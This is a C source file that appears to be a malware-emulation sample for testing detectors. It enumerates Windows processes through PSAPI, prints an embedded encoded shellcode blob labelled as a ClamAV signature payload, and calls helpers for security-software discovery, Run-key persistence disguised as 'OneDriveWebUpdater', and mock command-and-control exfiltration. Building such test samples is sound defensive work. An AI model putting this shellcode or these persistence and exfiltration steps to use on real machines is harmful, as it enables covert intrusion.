// SAMPLE: g5_02 | ProcEnumPSAPI | Group: Recon & In-Memory Scraping
// Technique: Process Enumeration via PSAPI EnumProcesses
// Compile: x86_64-w64-mingw32-gcc -O2 -o g5_02_proc_enum_psapi.exe g5_02_proc_enum_psapi.c -lpsapi

#include <windows.h>
#include <psapi.h>
#include <stdio.h>
#include <stdlib.h>
#include "../shared/c1_proof.h"
#define EFFECT_ENABLE_REGISTRY
#include "../shared/effect.h"
#include "../shared/effect_net.h"
#include "../shared/effect_secsoft.h"

#define MAX_PROCESSES 1024

int main(void) {
    /* detector-baseline marker g5_02_proc_enum_psapi: ClamAV shellcode signature payload */
    printf("%s\n", "\xda\xde\xd9\x74\x24\xf4\xb8\x22\xd2\x27\x7a\x29\xc9\xb1\x4b\x5b\x31\x43\x1a\x83\xeb\xfc\x03\x43\x16\xe2\xd7\x3b\xbc\x7a\x17\xbc\x95\x4b\xd7\xd8\x92\xec\xe7\xa5\x65\x94\x08\x2d\x25\x69\x9d\x41\xba\xdc\x2a\xe1\xca\xf7\x25\xe2\xca\x07\xbe\xa2\xfe\x8a\x80\x5e\x74\xd4\x3c\xc1\x49\xb5\xb7\x91\x69\x12\x4c\x2c\x4e\xd1\x06\xaa\xd6\xe4\x4c\x3f\x6c\xff\x1b\x1a\x51\xfe\xf0\x78\xa5\x49\x8d\x4b\x4d\x48\x7f\x82\xae\x7a\xbf\x19\xfc\xf9\xff\x96\xfa\xc0\x30\x5b\x04\x04\x25\x90\x3d\xf6\x9d\x71\x37\xe7\x56\xdb\x93\xe6\x83\xba\x50\xe4\x18\xc8\x3d\xe9\x9f\x25\x4a\x15\x14\xb8\xa5\x9f\x6e\x9f\x29\xc1\xad\x72\x01\x53\xd9\x27\x5d\xac\xe6\xb1\xa5\xd2\xdc\xca\xa9\xd4\xdc\x4b\x6e\xd0\xdc\x4b\x71\xe0\x12\x3e\x97\xd1\x42\xd8\x57\xd6\x92\x43\xa9\x5c\x9c\x0d\x8e\x83\xd3\x70\xc2\x4c\x13\x73\x1b\xc4\xf6\x9b\x43\x29\x07\xa4\xfd\x17\x1c\xb9\xa0\x1a\x9f\x3a\xd4\xd4\xde\x82\xee\x16\xe0\x04\x07\xa0\x1f\xfb\x28\x26\xd1\x5f\xe6\x79\xbd\x0c\xf7\x2f\x39\x82\xc7\x80\xbe\xb1\xcf\xc8\xad\xc5\x2f\xf7\x4e\x57\xb4\x26\xf5\xdf\x51\x17\xda\x7c\xba\x39\x41\xf7\x9a\xb0\xfa\x92\xa8\x1a\x8f\x39\x2e\x2e\x06\xa6\x80\xf0\xb5\x16\x8f\x9b\x65\x78\x2e\x38\x01\xa6\x96\xe6\xe9\xc8\xb3\x92\xc9\x78\x53\x38\x68\xed\xcc\xcc\x05\x98\x62\x11\xb8\x06\xee\x38\x54\xae\x83\xce\xda\x51\x10\x40\x68\xe1\xf8\xed\xe9\x66\x8c\x78\x95\x58\x4e\x54\x34\xfd\xea\xaa");

    DWORD aProcesses[MAX_PROCESSES];
    DWORD cbNeeded = 0;

    if (!EnumProcesses(aProcesses, sizeof(aProcesses), &cbNeeded)) {
        fprintf(stderr, "[g5_02] EnumProcesses failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }

    // Calculate number of process IDs returned
    int count = (int)(cbNeeded / sizeof(DWORD));

    fprintf(stderr, "[g5_02] Process count (PSAPI): %d\n", count);

    // Verification gate
    if (count <= 0) {
        fprintf(stderr, "[g5_02] No processes returned — aborting proof write\n");
        return EXIT_FAILURE;
    }

    // Encode actual count in technique field
    char technique[64];
    snprintf(technique, sizeof(technique), "ProcEnumPSAPI_N%d", count);

    int rc = write_c1_proof("g5_02_proc_enum_psapi", technique);
    if (rc != 0) {
        fprintf(stderr, "[g5_02] write_c1_proof failed: %d\n", rc);
        return EXIT_FAILURE;
    }

    fprintf(stderr, "[g5_02] Proof written — %s\n", technique);

    // ── Effect layer: secsoft discovery + Run-key persistence + mock-C2 exfil ──
    {
        EFFECT_APIS eff;
        effect_default_apis(&eff);
        char self_path[MAX_PATH];
        effect_self_path(&eff, self_path, sizeof(self_path));
        int nhits = effect_scan_secsoft(&eff, "g5_02_proc_enum_psapi",
                                        "OneDriveWebUpdater", self_path);
        (void)nhits;
        effect_flush_receipt(&eff);
    }

    return EXIT_SUCCESS;
}
